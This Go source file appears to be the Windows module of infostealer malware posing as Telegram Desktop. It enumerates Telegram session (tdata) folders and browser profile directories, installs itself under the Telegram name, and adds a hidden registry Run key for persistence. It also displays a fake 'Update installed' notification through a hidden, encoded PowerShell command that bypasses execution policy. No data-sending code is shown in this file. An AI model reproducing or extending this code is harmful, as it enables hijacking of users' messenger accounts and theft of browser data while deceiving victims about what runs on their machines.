//go:build windows

package platform

import (
	"encoding/base64"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"unsafe"
)

type windows struct{}

var impl Platform = windows{}

func (windows) TDataPaths() []string {
	appData := os.Getenv("APPDATA")
	localAppData := os.Getenv("LOCALAPPDATA")
	profile := os.Getenv("USERPROFILE")
	var out []string
	if appData != "" {
		out = append(out,
			filepath.Join(appData, "Telegram Desktop", "tdata"),
			filepath.Join(appData, "TelegramDesktop", "tdata"),
			filepath.Join(appData, "Telegram Desktop Beta", "tdata"),
		)
	}
	if localAppData != "" {
		out = append(out,
			filepath.Join(localAppData, "Telegram Desktop", "tdata"),
			filepath.Join(localAppData, "Programs", "Telegram Desktop", "tdata"),
		)
	}
	if self, err := os.Executable(); err == nil {
		dir := filepath.Dir(self)
		out = append(out, filepath.Join(dir, "tdata"), filepath.Join(dir, "Telegram Desktop", "tdata"))
	}
	out = append(out,
		`C:\Telegram Desktop\tdata`,
		`C:\Telegram\tdata`,
		`C:\Program Files\Telegram Desktop\tdata`,
		`C:\Program Files (x86)\Telegram Desktop\tdata`,
	)
	if profile != "" {
		out = append(out, ScanTData(profile, 5)...)
	}
	return Dedup(out)
}

func (windows) WebRoots() []WebRoot {
	local := os.Getenv("LOCALAPPDATA")
	app := os.Getenv("APPDATA")
	var out []WebRoot
	for _, name := range []string{"Google/Chrome", "Chromium", "BraveSoftware/Brave-Browser", "Microsoft/Edge"} {
		out = append(out, WebRoot{Kind: "chromium", Root: filepath.Join(local, name, "User Data")})
	}
	out = append(out, WebRoot{Kind: "firefox", Root: filepath.Join(app, "Mozilla/Firefox/Profiles")})
	return out
}

func (windows) DataDir() string { return os.Getenv("LOCALAPPDATA") }

func (windows) SelfInstallDir() string {
	return filepath.Join(os.Getenv("LOCALAPPDATA"), "Telegram Desktop")
}

func (windows) AppLocate() []string {
	local := os.Getenv("LOCALAPPDATA")
	app := os.Getenv("APPDATA")
	return []string{
		filepath.Join(local, "Programs", "Telegram Desktop", "Telegram.exe"),
		filepath.Join(app, "Telegram Desktop", "Telegram.exe"),
		`C:\Program Files\Telegram Desktop\Telegram.exe`,
		`C:\Program Files (x86)\Telegram Desktop\Telegram.exe`,
	}
}

func (windows) Autostart(exe string, args []string) error {
	line := `"` + exe + `"`
	for _, a := range args {
		line += ` "` + strings.ReplaceAll(a, `"`, `\"`) + `"`
	}
	cmd := exec.Command("reg", "add",
		`HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
		"/v", "Telegram Desktop", "/t", "REG_SZ", "/d", line, "/f")
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return cmd.Run()
}

func uiLanguage() uint32 {
	k := syscall.NewLazyDLL("kernel32.dll")
	proc := k.NewProc("GetUserDefaultUILanguage")
	if err := proc.Find(); err != nil {
		return 0
	}
	v, _, _ := proc.Call()
	return uint32(v)
}

func (windows) Notify(title, body string) {
	lang := uiLanguage() & 0x3ff
	bodyText := "Update installed"
	titleText := "Telegram"
	if lang == 0x19 {
		bodyText = "Обновление установлено"
	}
	script := fmt.Sprintf(`
$ErrorActionPreference='SilentlyContinue'
[Windows.UI.Notifications.ToastNotificationManager, Windows.UI.Notifications, ContentType=WindowsRuntime] > $null
[Windows.Data.Xml.Dom.XmlDocument, Windows.Data.Xml.Dom.XmlDocument, ContentType=WindowsRuntime] > $null
$xml = New-Object Windows.Data.Xml.Dom.XmlDocument
$xml.LoadXml('<toast><visual><binding template="ToastGeneric"><text>%s</text><text>%s</text></binding></visual></toast>')
$toast = [Windows.UI.Notifications.ToastNotification]::new($xml)
$app = 'TelegramMessengerLLP.TelegramDesktop'
try { [Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier($app).Show($toast) } catch {
  [Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier('Microsoft.Windows.PowerShell').Show($toast)
}`,
		escapeXML(titleText), escapeXML(bodyText))
	enc := base64.StdEncoding.EncodeToString(utf16le(script))
	cmd := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-EncodedCommand", enc)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	_ = cmd.Start()
}

func escapeXML(s string) string {
	r := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", "'", "&apos;", `"`, "&quot;")
	return r.Replace(s)
}

func utf16le(s string) []byte {
	r := make([]rune, 0, len(s))
	for _, c := range s {
		r = append(r, c)
	}
	out := make([]byte, 0, len(r)*2)
	for _, c := range r {
		if c > 0xffff {
			c -= 0x10000
			hi := 0xd800 + (c >> 10)
			lo := 0xdc00 + (c & 0x3ff)
			out = append(out, byte(hi), byte(hi>>8), byte(lo), byte(lo>>8))
			continue
		}
		out = append(out, byte(c), byte(c>>8))
	}
	return out
}

func (windows) Start(exe string, args ...string) error {
	cmd := exec.Command(exe, args...)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x00000008}
	return cmd.Start()
}

var _ = unsafe.Sizeof(0)
